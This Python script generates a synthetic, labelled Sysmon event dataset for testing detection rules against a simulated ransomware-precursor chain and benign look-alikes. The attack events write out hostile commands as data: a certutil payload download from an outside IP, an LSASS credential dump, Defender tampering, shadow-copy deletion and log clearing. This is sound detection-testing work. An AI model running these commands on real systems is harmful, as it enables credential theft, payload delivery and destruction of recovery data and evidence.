#!/usr/bin/env python3
"""Generate the labelled, synthetic Sysmon-style event dataset in data/.

Each event carries ``_expected``: the rule files (stem) that SHOULD match it.
Benign events that resemble attacks have ``_expected: []`` and test that the
rules' filters work. One benign event (SCCM encoded PowerShell) is expected to
match because the rule logic is correct; it is marked ``_benign: true`` to show
that triage, not the rule, decides it is harmless.

The attack chain is a simulation of common ransomware precursors. Nothing here
was executed; the events were written by hand from documented tool behaviour.
"""
from __future__ import annotations

import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

OUT = Path(__file__).resolve().parents[1] / "data" / "events.jsonl"
T0 = datetime(2026, 12, 3, 9, 0, tzinfo=timezone.utc)
SYS = "Microsoft-Windows-Sysmon/Operational"
pid = iter(range(4100, 9999, 37))


def t(minutes: float) -> str:
    return (T0 + timedelta(minutes=minutes)).strftime("%Y-%m-%dT%H:%M:%S.000Z")


def proc(minute, host, user, image, cmd, parent, expected=(), benign=False, note=""):
    e = {"UtcTime": t(minute), "Channel": SYS, "EventID": 1, "Computer": host, "User": user, "ProcessId": next(pid),
         "Image": image, "CommandLine": cmd, "ParentImage": parent, "_expected": list(expected)}
    if benign:
        e["_benign"] = True
    if note:
        e["_note"] = note
    return e


def access(minute, host, source, target, granted, expected=(), note=""):
    return {"UtcTime": t(minute), "Channel": SYS, "EventID": 10, "Computer": host, "SourceImage": source,
            "TargetImage": target, "GrantedAccess": granted, "_expected": list(expected), **({"_note": note} if note else {})}


W = "C:\\Windows\\System32\\"
PS = W + "WindowsPowerShell\\v1.0\\powershell.exe"
WORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
FIN, USER = "WS-FIN-07.corp.local", "CORP\\a.weber"

ATTACK = [
    proc(14.1, FIN, USER, PS, PS + " -nop -w hidden -enc JABjAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQA", WORD,
         ["proc_creation_win_office_spawns_shell", "proc_creation_win_powershell_encoded"], note="macro in Invoice_7781.docm"),
    proc(14.7, FIN, USER, W + "certutil.exe", W + "certutil.exe -urlcache -split -f http://198.51.100.200/p.dat C:\\Users\\Public\\p.dll", PS,
         ["proc_creation_win_certutil_download"]),
    proc(16.0, FIN, USER, W + "whoami.exe", "whoami /all", PS, ["proc_creation_win_account_discovery"]),
    proc(16.5, FIN, USER, W + "net.exe", 'net group "domain admins" /domain', PS, ["proc_creation_win_account_discovery"]),
    proc(18.0, FIN, USER, W + "schtasks.exe",
         'schtasks /create /tn "OneDrive Sync Helper" /tr "rundll32 C:\\Users\\Public\\p.dll,Start" /sc onlogon /rl highest', PS,
         ["proc_creation_win_schtasks_persistence"]),
    proc(22.0, FIN, USER, W + "rundll32.exe", W + "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Users\\Public\\lsass.dmp full", PS,
         ["proc_creation_win_comsvcs_minidump"]),
    access(22.0, FIN, W + "rundll32.exe", W + "lsass.exe", "0x1fffff", ["proc_access_win_lsass_access"]),
    proc(30.0, FIN, USER, PS, PS + " Set-MpPreference -DisableRealtimeMonitoring $true -ExclusionPath C:\\Users\\Public", PS,
         ["proc_creation_win_defender_tampering"]),
    proc(41.0, FIN, USER, W + "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet", PS, ["proc_creation_win_shadow_copy_deletion"]),
    proc(42.0, FIN, USER, W + "wevtutil.exe", "wevtutil.exe cl Security", PS, ["proc_creation_win_event_log_cleared"]),
    proc(42.2, FIN, USER, W + "wevtutil.exe", "wevtutil.exe cl System", PS, ["proc_creation_win_event_log_cleared"]),
]

BENIGN = [
    proc(2.0, FIN, USER, WORD, f'"{WORD}" /n "C:\\Users\\a.weber\\Documents\\Budget.docx"', "C:\\Windows\\explorer.exe", note="normal Word start"),
    proc(5.0, "WS-HR-03.corp.local", "CORP\\j.fischer", PS, PS + " -ExecutionPolicy Bypass -File C:\\Scripts\\inventory.ps1",
         "C:\\Windows\\explorer.exe", note="admin script, not encoded"),
    proc(6.0, "WS-HR-03.corp.local", "CORP\\j.fischer", W + "certutil.exe", "certutil -hashfile C:\\Tools\\setup.exe SHA256", W + "cmd.exe",
         note="hash check, not a download"),
    proc(7.0, "WS-HR-03.corp.local", "CORP\\j.fischer", W + "whoami.exe", "whoami", W + "cmd.exe", note="plain whoami"),
    proc(7.5, "WS-HR-03.corp.local", "CORP\\j.fischer", W + "net.exe", "net use Z: \\\\fileserver\\share", W + "cmd.exe", note="drive mapping"),
    proc(8.0, FIN, "NT AUTHORITY\\SYSTEM", W + "schtasks.exe",
         'schtasks /create /tn "GoogleUpdateTaskMachineUA" /tr "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe /ua" /sc hourly',
         "C:\\Program Files (x86)\\Google\\Update\\GoogleUpdate.exe", note="updater, filtered"),
    access(9.0, FIN, "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.24090.11-0\\MsMpEng.exe", W + "lsass.exe", "0x1410",
           note="antivirus scan, filtered"),
    access(9.5, FIN, W + "svchost.exe", W + "lsass.exe", "0x1000", note="limited query access"),
    proc(10.0, FIN, USER, W + "rundll32.exe", W + "rundll32.exe shell32.dll,Control_RunDLL desk.cpl", "C:\\Windows\\explorer.exe",
         note="control panel"),
    proc(11.0, "SRV-BKP-01.corp.local", "CORP\\svc_backup", W + "vssadmin.exe", "vssadmin list shadows", W + "cmd.exe", note="listing only"),
    proc(11.5, "SRV-BKP-01.corp.local", "CORP\\svc_backup", W + "wevtutil.exe", "wevtutil qe Security /c:5 /f:text", W + "cmd.exe",
         note="query, not clear"),
    proc(12.0, FIN, USER, PS, PS + " Get-MpPreference", "C:\\Windows\\explorer.exe", note="read-only Defender query"),
    proc(25.0, "SRV-UPD-01.corp.local", "NT AUTHORITY\\SYSTEM", PS,
         PS + " -NoLogo -NonInteractive -enc RwBlAHQALQBIAG8AdABGAGkAeAA=", "C:\\Windows\\CCM\\CcmExec.exe",
         ["proc_creation_win_powershell_encoded"], benign=True, note="SCCM compliance script (Get-HotFix); benign true positive"),
]


def main() -> None:
    events = sorted(ATTACK + BENIGN, key=lambda e: e["UtcTime"])
    OUT.parent.mkdir(exist_ok=True)
    OUT.write_text("\n".join(json.dumps(e) for e in events) + "\n", encoding="utf-8")
    print(f"wrote {len(events)} events ({len(ATTACK)} attack, {len(BENIGN)} benign) to {OUT}")


if __name__ == "__main__":
    main()
